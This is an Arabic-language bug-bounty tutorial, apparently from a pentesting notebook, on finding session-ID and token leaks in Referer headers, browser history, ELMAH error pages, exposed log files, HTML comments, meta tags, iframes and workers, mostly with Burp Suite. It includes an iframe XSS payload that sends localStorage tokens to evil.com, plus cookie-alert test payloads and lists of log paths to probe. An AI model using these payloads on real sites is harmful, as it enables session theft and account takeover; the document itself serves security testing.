> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/reference/README|📁 reference]]

---

## الدليل الشامل لصيد ثغرات تسريب Session ID والتوكنات في الأماكن غير المتوقعة (Miscellaneous Bugs) خطوة بخطوة

بعد رحلتنا مع انتهاء الجلسة، نصل إلى ثغرات متفرقة لكنها خطيرة. هذه الثغرات تحدث عندما يظهر Session ID أو التوكنات في أماكن لا يجب أن تظهر فيها أبداً. سأشرح كل نوع بالتفصيل مع خطوات عملية في Burp Suite.

---

### **مقدمة: لماذا هذه الثغرات خطيرة؟**

Session ID هو مفتاح حساب المستخدم. إذا وجدته في مكان غير متوقع، يمكنك استخدامه لسرقة الجلسة. هذه الثغرات قد تكون بسيطة لكن تأثيرها كبير:

| مكان التسريب | طريقة الاستغلال |
|--------------|-----------------|
| Referer Header | سرقة التوكن عبر رابط خارجي |
| سجل المتصفح | أي شخص يستخدم نفس الجهاز |
| مشاركة الرابط | نشر التوكن عن غير قصد |
| تقارير الأخطاء | موظفون أو هاكرز يطلعون على logs |
| HTML comments | مبرمج ينسى تنظيف الكود |


### **1. Session ID في Referer Header (عند الانتقال لموقع آخر)**

#### ما الذي يحدث؟
عند النقر على رابط خارجي من موقع يحتوي على Session ID في URL، المتصفح يرسل `Referer` header يحتوي على الرابط الكامل بما فيه التوكن.

#### مثال من CSRF Lab :
في مختبر Web Security Academy، كان هناك تطبيق يتحقق من Referer header. الباحث استخدم `<meta name="referrer" content="no-referrer">` لتجاوز الحماية. هذا يعني أن Referer header يمكن أن يحتوي على معلومات حساسة.

#### في Burp Suite:

**الخطوة 1: اكتشاف إذا كان التوكن في URL**
1. سجل دخولك وتصفح التطبيق
2. في Proxy → HTTP history، افحص URLs
3. ابحث عن Session ID في الرابط:
```http
GET /dashboard?session=abc123 HTTP/1.1  // كارثة!
```

**الخطوة 2: اختبار التسريب عبر Referer**
1. أنشئ صفحة HTML بسيطة على خادمك:
```html
<html>
<body>
  <a href="https://evil.com/collect">Click me to test Referer leak</a>
</body>
</html>
```

2. استضفها على موقع تتحكم فيه (أو استخدم Burp Collaborator)

3. في المتصفح حيث أنت مسجل دخولك، افتح الصفحة واضغط على الرابط

4. في خادمك، افحص logs. إذا رأيت شيئاً مثل:
```http
GET /collect HTTP/1.1
Referer: https://target.com/dashboard?session=abc123
```
هذا يعني أن التوكن سُرب عبر Referer!

**الخطوة 3: استخدام Burp Collaborator للاختبار**
1. في Burp، اذهب إلى Burp Collaborator client
2. انسخ الرابط المولد (مثل `http://xyz.burpcollaborator.net`)
3. أنشئ صفحة HTML برابط لـ Collaborator
4. افتحها في المتصفح وأنت مسجل دخولك
5. في Collaborator، افحص التفاعلات - إذا ظهر `Referer` مع التوكن، الثغرة موجودة

#### الحماية من OWASP:
يجب استخدام `SameSite` وعدم وضع Session ID في URL أبداً .


### **2. Session ID في سجل المتصفح**

#### ما الذي يحدث؟
إذا كان Session ID في URL، فإنه يُسجل في تاريخ المتصفح. أي شخص يستخدم نفس الجهاز يمكنه فتح التاريخ ورؤية الروابط التي تحتوي على التوكنات.

#### في المتصفح:
1. سجل دخولك إلى تطبيق يضع Session ID في URL
2. افتح تاريخ المتصفح (Ctrl+H أو Cmd+H)
3. ابحث عن روابط تحتوي على `session=` أو `token=`
4. إذا وجدت، هذه ثغرة

#### اختبار عملي:
```bash
# في متصفح Chrome، يمكنك تصدير التاريخ
# Settings → Privacy and security → Clear browsing data (لكن لا تمسحه!)
# أو استخدم أدوات تحليل التاريخ
```

#### التوصية من STIG :
> "Using a session ID that is copied to the URL introduces the risks that the session ID information will be written to log files, made available in browser history files, or made publicly available within the URL."


### **3. Session ID في مشاركة الرابط**

#### ما الذي يحدث؟
المستخدم ينسخ رابطاً من المتصفح (ظناً منه أنه رابط آمن) ويرسله لصديق. إذا كان الرابط يحتوي على Session ID، فالصديق قد يسرق الجلسة.

#### في Burp Suite:
1. تصفح التطبيق وابحث عن Session ID في URL
2. انسخ الرابط من شريط العنوان
3. الصقه في محرر نصوص
4. إذا رأيت `session=abc123` أو `token=xyz`، هذه ثغرة

#### مثال:
```http
https://target.com/dashboard?session=abc123  // كارثة!
https://target.com/profile/eyJhbGciOiJIUzI1NiIs...  // كارثة! JWT في URL
```


### **4. Session ID في نسخ/لصق**

هذا مرتبط بالنقطة السابقة. المستخدم قد ينسخ نصاً من الموقع (مثل خطأ) ويشاركه، وقد يكون Session ID موجوداً في النص.


### **5. Session ID في صور (Screenshots)**

#### ما الذي يحدث؟
المستخدم يأخذ لقطة شاشة (screenshot) للصفحة لمشاركتها مع زميل أو للإبلاغ عن مشكلة. إذا كانت الصورة تحتوي على Session ID ظاهراً في URL أو في واجهة المستخدم، فإن التوكن يُسرب.

#### كيف تختبر:
1. تصفح التطبيق وابحث عن Session ID في URL
2. خذ لقطة شاشة للصفحة
3. إذا كان التوكن ظاهراً في شريط العنوان، هذه ثغرة

#### سيناريو من Selenium :
في اختبارات Selenium، عند أخذ screenshots، قد يتم تسجيل Session ID إذا كان في URL. في بعض الأخطاء، تظهر رسائل مثل "InvalidSessionIdException" تؤكد وجود Session ID.


### **6. Session ID في تقارير الأخطاء**

#### مثال حقيقي من ELMAH :
ELMAH (Error Logging Modules and Handlers) هي أداة لتسجيل أخطاء التطبيقات. إذا لم يتم تكوينها بشكل صحيح، يمكن لأي شخص غير مسجل الدخول الوصول إلى `elmah.axd` أو `errorlog.axd` ورؤية:
- Session ID values
- Full path or request variables

#### تأثير الثغرة (CVSS 6.9 Medium) :
مهاجم غير مصادق (Unauthenticated) يمكنه عرض طلبات الويب المرسلة إلى الخادم، بما في ذلك Session IDs.

#### كيف تختبر في Burp:
1. جرب الوصول إلى:
```http
https://target.com/elmah.axd
https://target.com/errorlog.axd
https://target.com/logs
https://target.com/debug
https://target.com/trace.axd
```

2. إذا ظهرت صفحة تعرض أخطاء أو طلبات، ابحث عن Session ID في البيانات المعروضة

3. حتى لو كانت الصفحة محمية بكلمة مرور، جرب الوصول بدون مصادقة - بعض التكوينات تسمح بالوصول عن بُعد .

#### الحل:
في `web.config`:
```xml
<elmah>
    <security allowRemoteAccess='0' />
</elmah>
```


### **7. Session ID في logs الخادم المتاحة**

#### ما الذي يحدث؟
إذا كانت سجلات الخادم (server logs) متاحة للعامة (مثل `/logs/access.log`)، فإن أي Session ID في URLs يكون مكشوفاً.

#### كيف تختبر:
1. جرب مسارات logs شائعة:
```http
https://target.com/logs/access.log
https://target.com/logs/error.log
https://target.com/logs
https://target.com/storage/logs/laravel.log
https://target.com/var/log/apache2/access.log
```

2. إذا ظهر الملف، ابحث عن `session=` أو `token=`

#### سيناريو من STIG :
"Using a session ID that is copied to the URL introduces the risks that the session ID information will be written to log files."


### **8. Session ID في logs العميل (Developer Console)**

#### ما الذي يحدث؟
بعض التطبيقات تطبع Session ID في Console لأغراض التصحيح (debugging). المطورون ينسون إزالتها قبل الإطلاق.

#### في المتصفح:
1. افتح Developer Tools (F12)
2. اذهب إلى Console tab
3. ابحث عن أي رسائل تحتوي على `session`, `token`, `auth`
4. امسح السجل (clear console) ثم تصفح التطبيق مجدداً وراقب أي رسائل جديدة

#### مثال:
```javascript
// كود خطير في الإنتاج
console.log('User session:', sessionId);
```


### **9. توكنات في HTML comments**

#### ما الذي يحدث؟
المطورون يضعون أحياناً تعليقات في HTML تحتوي على معلومات حساسة، وينسون إزالتها.

#### في Burp Suite:
1. في Proxy → HTTP history، افحص كل استجابات HTML
2. اضغط Ctrl+F وابحث عن:
   - `<!--` (لرؤية كل التعليقات)
   - `token`
   - `session`
   - `secret`
   - `api_key`

#### مثال:
```html
<!-- TODO: Remove debug token before launch: eyJhbGciOiJIUzI1NiIs... -->
```

#### ثغرة Go HTML Template :
في حزمة `html/template` في Go، كان هناك خطأ في معالجة التعليقات داخل `<script>` tags، مما قد يؤدي إلى XSS. هذا يوضح أن التعليقات ليست آمنة دائماً.


### **10. توكنات في meta tags**

#### ما الذي يحدث؟
المطورون قد يضعون توكنات في meta tags لاستخدامها بواسطة JavaScript. هذه meta tags يمكن رؤيتها في مصدر الصفحة.

#### في المتصفح:
1. افتح صفحة، انقر يمين واختر "View Page Source"
2. ابحث عن `<meta` tags
3. ابحث عن أي `content` يحتوي على `token` أو `session`

#### مثال من Drupal issue :
```html
<meta name="csrf-token" content="abc123">
<meta name="api-key" content="sk_live_...">
```

#### كيف تختبر:
```javascript
// في Console المتصفح
const metaToken = document.querySelector('meta[name="csrf-token"]')?.content;
console.log('CSRF token:', metaToken); // قد يكون سرياً!
```


### **11. توكنات في iframe sources**

#### ما الذي يحدث؟
عند استخدام iframe، قد يكون `src` يحتوي على توكنات. هذه التوكنات تظهر في DOM ويمكن استخراجها.

#### مثال من Open WebUI (CVE-2026, GHSA-xc8p-9rr6-97r2) :
في Open WebUI، كان هناك ثغرة Stored XSS عبر iframe. المهاجم يعدل `src` لـ iframe ويضيف JavaScript يسرق التوكنات من localStorage.

```html
<iframe src="javascript:fetch('https://evil.com/steal?token='+localStorage.getItem('token'))" sandbox="allow-scripts allow-same-origin">
```

#### كيف تختبر:
1. في صفحة، ابحث عن iframe tags:
```html
<iframe src="https://target.com/profile?token=abc123"></iframe>
```

2. إذا رأيت توكن في `src`، هذه ثغرة

3. اختبر XSS عبر iframe:
```html
<iframe src="javascript:alert(document.cookie)"></iframe>
```


### **12. توكنات في Web Workers**

#### ما الذي يحدث؟
Web Workers هي كود JavaScript يعمل في خلفية المتصفح. قد تحتوي على توكنات في شيفرتها المصدرية.

#### في المتصفح:
1. افتح Developer Tools → Sources
2. ابحث عن أي Web Worker files (عادة ملفات `.js` منفصلة)
3. افحص محتواها بحثاً عن `token` أو `session`

#### كيف تكتشف Web Workers:
```javascript
// في Console، يمكنك رؤية workers المسجلة
navigator.serviceWorker.getRegistrations().then(regs => console.log(regs));
```


### **13. توكنات في Service Workers**

#### ما الذي يحدث؟
Service Workers هي نوع خاص من Web Workers يمكنها اعتراض الطلبات وتخزين البيانات. قد تخزن توكنات في cache.

#### في المتصفح:
1. افتح Developer Tools → Application → Service Workers
2. افحص Service Worker النشط
3. اذهب إلى Cache Storage و IndexedDB
4. ابحث عن أي توكنات مخزنة

#### مثال من Open WebUI :
الثغرة استغلت iframe لكنها تؤثر على Service Workers أيضاً. أي كود JavaScript يمكنه الوصول إلى `localStorage` و `sessionStorage`.


### **14. تقنيات متقدمة: استخدام Nuclei للبحث عن التسريبات**

يمكنك أتمتة البحث عن هذه الثغرات باستخدام Nuclei:

```bash
# البحث عن ELMAH endpoints
nuclei -u https://target.com -id elmah

# البحث عن logs مكشوفة
nuclei -u https://target.com -id exposed-logs

# البحث عن ملفات التكوين
nuclei -u https://target.com -id config-file
```


### **15. استخدام Burp Passive Scanner**

أضف قواعد مخصصة في Passive Scanner للبحث عن:
- `session=` في URLs
- `token=` في URLs
- `apiKey` في HTML comments
- `secret` في meta tags

1. اذهب إلى Target → Scope → Include in scope
2. في Extender → BApp Store، ابحث عن "Passive Scanner" extensions
3. أنشئ قواعد بحث مخصصة


### **قائمة مرجعية سريعة للاختبار مع Burp**

| الثغرة | الاختبار في Burp | النتيجة المتوقعة |
|--------|------------------|------------------|
| Referer leak | اعترض طلب لموقع خارجي | `Referer` يحتوي على التوكن |
| سجل المتصفح | افحص History يدوياً | روابط تحتوي على `session=` |
| مشاركة الرابط | انسخ الرابط من العنوان | التوكن ظاهر في الرابط |
| تقارير الأخطاء | جرب `/elmah.axd` | صفحة تعرض Session IDs |
| logs الخادم | جرب `/logs/access.log` | ملف نصي يحتوي على توكنات |
| HTML comments | ابحث في الاستجابات عن `<!--` | تعليقات تحتوي على توكنات |
| meta tags | ابحث عن `<meta name="csrf-token"` | قيمة token ظاهرة |
| iframe | ابحث عن `<iframe src=` | توكن في `src` attribute |
| Web Workers | افحص Sources → Workers | كود يحتوي على توكنات |


### **المراجع المهمة من التقارير الحقيقية**

| المصدر | الثغرة | التأثير |
|--------|--------|---------|
| **CSRF Lab**  | Referer header leak | تسريب توكنات عبر الروابط الخارجية |
| **STIG V-222581**  | Session ID in URL | تسريب في logs, history, referer |
| **ELMAH CVE**  | Error logs مكشوفة | Session ID في تقارير الأخطاء |
| **Open WebUI GHSA**  | XSS عبر iframe | سرقة توكنات من localStorage |
| **Go template CVE**  | HTML comments في `<script>` | XSS عبر التعليقات |


### **الخلاصة النهائية**

هذه الثغرات قد تكون بسيطة لكنها خطيرة لأنها تعرض Session ID في أماكن غير متوقعة:

1. **ابدأ بفحص كل استجابة HTML** - ابحث عن تعليقات و meta tags
2. **اختبر Referer leak** - استخدم Burp Collaborator
3. **جرب endpoints معروفة** مثل `/elmah.axd` و `/logs`
4. **افحص URLs** - هل Session ID ظاهر؟
5. **اختبر iframe و Web Workers** - قد تحتوي على توكنات

**تذكر:** وجود Session ID في أي مكان عام (URL, logs, comments) يعني أن أي شخص يمكنه سرقته. هذه ثغرات Account Takeover مباشرة.